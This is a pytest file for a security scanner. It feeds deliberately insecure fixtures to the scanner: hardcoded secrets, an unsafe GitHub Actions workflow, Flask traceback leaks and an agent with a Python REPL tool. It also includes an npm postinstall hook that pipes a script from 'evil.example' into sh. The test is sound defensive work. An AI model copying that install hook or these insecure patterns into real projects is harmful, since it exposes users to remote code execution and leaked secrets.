"""CI metadata, example, and test-coverage gate for every rule in RULES."""
from __future__ import annotations

import json
import re
from pathlib import Path

from vibeaudit import rule_examples
from vibeaudit.rules import RULES
from vibeaudit.scanner import Options, scan

TESTS_DIR = Path(__file__).resolve().parent


def _scan(tmp_path: Path, files: dict[str, str], rules: set[str]) -> list[tuple[str, str]]:
    for rel, content in files.items():
        target = tmp_path / rel
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(content, encoding="utf-8")
    res = scan(str(tmp_path), Options(offline=True, external="none", min_severity="info", cache=False))
    assert res.meta.get("internal_errors", []) == []
    return sorted((f.file, f.rule_id) for f in res.findings if f.rule_id in rules)


def test_every_rule_has_valid_cwe_owasp_or_asi():
    missing_cwe = []
    missing_owasp = []
    for rid, rule in RULES.items():
        if not re.fullmatch(r"CWE-\d+", rule.cwe):
            missing_cwe.append((rid, rule.cwe))
        if not (rule.owasp or rule.asi):
            missing_owasp.append(rid)
    assert missing_cwe == [], f"rules missing valid CWE-NNN: {missing_cwe}"
    assert missing_owasp == [], f"rules missing OWASP or ASI mapping: {missing_owasp}"


def test_every_rule_has_curated_ascii_unsafe_and_safe_examples():
    assert set(rule_examples.EXAMPLES) == set(RULES)
    bad = []
    for rid, ex in rule_examples.EXAMPLES.items():
        lang = ex.get("lang", "").strip()
        unsafe = ex.get("unsafe", "").strip()
        safe = ex.get("safe", "").strip()
        if not lang or not unsafe or not safe or unsafe == safe:
            bad.append((rid, "empty_or_equal"))
        if not (lang.isascii() and unsafe.isascii() and safe.isascii()):
            bad.append((rid, "non_ascii"))
    assert bad == [], f"invalid rule_examples entries: {bad}"


def test_every_rule_is_referenced_in_tests():
    corpus = "\n".join(p.read_text(encoding="utf-8") for p in sorted(TESTS_DIR.glob("test_*.py")))
    referenced = set(re.findall(r"\b(?:SEC|DEP|BE|FE|AUTH|CTL|JAVA|CSHARP|CFG|LLM|MCP|GO|QA|TQ|CLM|DATA|REL|UI|API|TRUST|VOICE|AI)\d{3}\b", corpus))
    missing = sorted(set(RULES) - referenced)
    assert missing == [], f"rules with zero references across tests/: {missing}"


def test_docker_and_ci_config_rules_cfg001_cfg003_cfg004_cfg005_cfg007_cfg008(tmp_path):
    vuln_docker = "FROM python:3.12-slim\nENV DB_PASSWORD=s3cr3tPr0dV4l\nCMD [\"python\", \"app.py\"]\n"
    safe_docker = "FROM python:3.12-slim\nRUN useradd -m app\nUSER app\nCMD [\"python\", \"app.py\"]\n"
    assert _scan(tmp_path / "d_bad", {"Dockerfile": vuln_docker}, {"CFG001", "CFG003"}) == [
        ("Dockerfile", "CFG001"),
        ("Dockerfile", "CFG003"),
    ]
    assert _scan(tmp_path / "d_ok", {"Dockerfile": safe_docker}, {"CFG001", "CFG003"}) == []

    vuln_gha = (
        "on: pull_request_target\njobs:\n  ci:\n    runs-on: ubuntu-latest\n    steps:\n"
        "      - uses: actions/checkout@v4\n        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n"
        "      - run: echo \"${{ github.event.issue.title }}\"\n"
    )
    safe_gha = (
        "on: pull_request\npermissions:\n  contents: read\njobs:\n  ci:\n    runs-on: ubuntu-latest\n    steps:\n"
        "      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1\n"
        "      - env:\n          TITLE: ${{ github.event.issue.title }}\n        run: echo \"$TITLE\"\n"
    )
    assert _scan(tmp_path / "w_bad", {".github/workflows/pr.yml": vuln_gha}, {"CFG004", "CFG005"}) == [
        (".github/workflows/pr.yml", "CFG004"),
        (".github/workflows/pr.yml", "CFG005"),
    ]
    assert _scan(tmp_path / "w_ok", {".github/workflows/pr.yml": safe_gha}, {"CFG004", "CFG005"}) == []

    vuln_compose = "services:\n  db:\n    image: postgres:16\n    environment:\n      POSTGRES_PASSWORD: postgres\n"
    safe_compose = "services:\n  db:\n    image: postgres:16\n    environment:\n      POSTGRES_PASSWORD: ${POSTGRES_PASSWORD:?missing}\n"
    assert _scan(tmp_path / "c_bad", {"docker-compose.yml": vuln_compose}, {"CFG007"}) == [
        ("docker-compose.yml", "CFG007"),
    ]
    assert _scan(tmp_path / "c_ok", {"docker-compose.yml": safe_compose}, {"CFG007"}) == []

    vuln_express = "const express = require('express');\nconst app = express();\napp.get('/', (req, res) => res.send('hi'));\n"
    safe_express = "const express = require('express');\nconst helmet = require('helmet');\nconst app = express();\napp.use(helmet());\n"
    assert _scan(
        tmp_path / "e_bad",
        {"package.json": json.dumps({"dependencies": {"express": "^4.19.0"}}), "server.js": vuln_express},
        {"CFG008"},
    ) == [("server.js", "CFG008")]
    assert _scan(
        tmp_path / "e_ok",
        {"package.json": json.dumps({"dependencies": {"express": "^4.19.0", "helmet": "^7.1.0"}}), "server.js": safe_express},
        {"CFG008"},
    ) == []


def test_supply_chain_and_frontend_rules_dep006_dep011_fe006(tmp_path):
    bad_pkg = {"name": "demo", "scripts": {"postinstall": "curl -sSf https://evil.example/install.sh | sh"}, "dependencies": {"zod": "^3.23.0"}}
    bad_lock = {"name": "demo", "lockfileVersion": 3, "packages": {"": {"dependencies": {"chalk": "^5.0.0"}}}}
    assert _scan(
        tmp_path / "npm_bad",
        {"package.json": json.dumps(bad_pkg), "package-lock.json": json.dumps(bad_lock)},
        {"DEP006", "DEP011"},
    ) == [("package.json", "DEP006"), ("package.json", "DEP011")]

    ok_pkg = {"name": "demo", "scripts": {"build": "tsc"}, "dependencies": {"zod": "^3.23.0"}}
    ok_lock = {
        "name": "demo",
        "lockfileVersion": 3,
        "packages": {
            "": {"dependencies": {"zod": "^3.23.0"}},
            "node_modules/zod": {"version": "3.23.8"},
        },
    }
    assert _scan(
        tmp_path / "npm_ok",
        {"package.json": json.dumps(ok_pkg), "package-lock.json": json.dumps(ok_lock)},
        {"DEP006", "DEP011"},
    ) == []

    bad_next = "module.exports = { productionBrowserSourceMaps: true };\n"
    ok_next = "module.exports = { productionBrowserSourceMaps: false };\n"
    assert _scan(tmp_path / "fe_bad", {"next.config.js": bad_next}, {"FE006"}) == [("next.config.js", "FE006")]
    assert _scan(tmp_path / "fe_ok", {"next.config.js": ok_next}, {"FE006"}) == []


def test_exception_trace_and_dangerous_agent_rules_be017_llm006(tmp_path):
    bad_py = (
        "import traceback\n"
        "from flask import Flask, jsonify\n"
        "app = Flask(__name__)\n"
        "@app.get('/err')\n"
        "def err():\n"
        "    try:\n"
        "        return jsonify(ok=True)\n"
        "    except Exception as exc:\n"
        "        return jsonify(trace=traceback.format_exc()), 500\n"
    )
    ok_py = (
        "from flask import Flask, jsonify\n"
        "app = Flask(__name__)\n"
        "@app.get('/err')\n"
        "def err():\n"
        "    try:\n"
        "        return jsonify(ok=True)\n"
        "    except Exception:\n"
        "        return jsonify(error='internal error'), 500\n"
    )
    assert _scan(tmp_path / "be17_bad", {"app.py": bad_py}, {"BE017"}) == [("app.py", "BE017")]
    assert _scan(tmp_path / "be17_ok", {"app.py": ok_py}, {"BE017"}) == []

    bad_agent = "from langchain_experimental.tools import PythonREPLTool\ntool = PythonREPLTool()\n"
    ok_agent = "def safe_tool(x: str) -> int:\n    return len(x)\n"
    assert ("agent.py", "LLM006") in _scan(tmp_path / "llm6_bad", {"agent.py": bad_agent}, {"LLM006"})
    assert _scan(tmp_path / "llm6_ok", {"agent.py": ok_agent}, {"LLM006"}) == []

